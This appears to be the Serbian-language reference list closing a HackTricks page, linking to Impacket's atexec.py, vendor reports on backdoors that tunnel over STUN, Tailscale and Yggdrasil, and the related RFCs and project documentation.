- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [APT NightEagle: GhostContainer i tuneliranje](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - Linux backdoor ClingSTUN zloupotrebljava javnu STUN infrastrukturu](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - Pomoćni alati za prolazak sesije kroz NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - Zahtevi za ponašanje NAT-a za unicast UDP](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat README](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Kothamine malware koristi Tailscale tailcat da izbegne mrežnu detekciju](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack README](https://github.com/yggdrasil-network/yggstack)
- [65] [Konfiguracija Yggdrasil-a: povezivanje sa peer-ovima](https://yggdrasil-network.github.io/configuration.html)
- [66] [Česta pitanja o Yggdrasil-u: anonimnost i peering](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: backdoor MythicRatatoskr sa podrškom za Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)

{{#include ../banners/hacktricks-training.md}}
